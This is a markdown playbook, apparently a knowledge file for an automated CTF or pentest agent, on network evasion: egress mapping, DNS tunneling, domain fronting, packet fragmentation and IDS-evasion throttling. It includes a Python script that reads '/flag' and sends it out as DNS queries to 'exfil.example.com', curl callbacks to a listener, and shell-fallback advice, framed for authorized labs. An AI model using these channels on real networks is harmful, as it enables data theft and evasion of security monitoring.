---
id: evasion/network-evasion
title: Network Evasion, Covert Channels & Traffic Obfuscation
domain: evasion
tags: [network, evasion, dns-tunnel, fragmentation, domain-fronting, covert-channel, proxy, tls, rate-limit, ids]
triggers: [network, ids, ips, egress, firewall, tunnel, dns, exfil, fragmented, blocked, proxy, covert]
summary: Move data and traffic past network filters/IDS using DNS tunneling, fragmentation, domain fronting, allowed protocols, and rate shaping.
---
# Network Evasion, Covert Channels & Traffic Obfuscation

## 1. Map Egress & Filtering
```bash
curl -s -m 5 http://ifconfig.me 2>/dev/null || curl -s -m 5 https://api.ipify.org
getent hosts <allowed-domain> 2>/dev/null || nslookup <allowed-domain> 2>/dev/null
# test DNS/HTTP/HTTPS/ICMP egress to your listener (authorized lab)
curl -s -m 5 http://<listener>:<port>/ping
```
- Determine what is allowed: DNS (53), HTTP/HTTPS (80/443), ICMP, raw TCP, specific proxy, allowlisted domains.
- Check proxy env vars (`env | rg -i proxy`), `/etc/resolv.conf`, `/etc/hosts`, routing table.

## 2. DNS Tunneling / Exfil
- If only DNS egress is allowed, encode data in query labels (`<base32-chunk>.domain.tld`) and read DNS logs on the authoritative server; or use TXT records for download.
- Python minimal exfil (when you control a DNS listener or have logging):
```python
import base64, socket, subprocess
data = open('/flag','rb').read()
for i in range(0, len(data), 30):
    chunk = base64.b32encode(data[i:i+30]).decode().rstrip('=')
    subprocess.run(['getent', 'hosts', f'{chunk}.exfil.example.com'])
```
- Check DNS resolver caching/TTL; keep chunks unique; fall back to `dig`/`nslookup` if available.
- Use TXT queries for larger payloads (64+ bytes per record) if you control authoritative zone.

## 3. HTTP/HTTPS Covert Channels
- **Domain fronting**: connect to allowed CDN hostname with `Host`/SNI mismatch (e.g., `curl --resolve allowed-cdn:443:<ip> -H 'Host: target' https://allowed-cdn/`); only if CDN allows.
- **Subdomain/URL path encoding**: send data in `Host: <b64>.allowed.com`, path segments, or headers to a listener on an allowed domain.
- **WebSocket / long-polling** over 443 if allowed.
- **TLS SNI / JA3**: use standard `curl`/Python TLS fingerprints; avoid unusual clients that trigger IDS.

## 4. Packet Fragmentation & Low-Level Tricks
- `nmap -f`/`-ff` (fragmented packets) if installed; `hping3` likely absent; Python `scapy` may not be installed (check).
- Small TCP segments with `TCP_NODELAY`, slow drip to evade signatures; avoid high-rate scans.
- Source port 53/80/443 sometimes bypasses egress ACLs; try binding local port if permitted.
- IPv6 may bypass IPv4-only filters if network supports it; check `ip -6 addr`.
- ICMP payload tunneling if outbound ICMP allowed (encode data in echo payload; need listener).

## 5. Rate Limiting & IDS Evasion
- Throttle requests (1-3 req/s), randomize User-Agent/Accept-Language, add realistic headers/referer.
- Avoid sequential IDs/scans that look like brute force; use `sleep` jitter (0.5-2s) between probes.
- For web fuzzing, use small targeted wordlists and stop on first hit; don't run full directory brute force.
- Use HTTP keep-alive/pipelining only when needed; spread bursts across time.

## 6. Practical Use in Multi-Stage Chains
- If reverse shell outbound is blocked, use HTTP(S) callback to an allowed domain or DNS exfil; if inbound is blocked, use bind shell on an internal port reachable through pivot.
- For pivots, tunnel over SSH (port 22 often allowed) or HTTPS; see `intranet/pivot-triage`.
- Always test the channel with a tiny marker before sending real data/flag.

## Pitfalls
- Do not exfiltrate outside the challenge environment; all listeners must be within the authorized lab or your own controlled infrastructure.
- DNS exfil can be slow and lossy; add sequence numbers and retransmit missing chunks.
- Rate limits may trigger temporary IP bans; keep a backoff and record working rates in `facts.jsonl`.
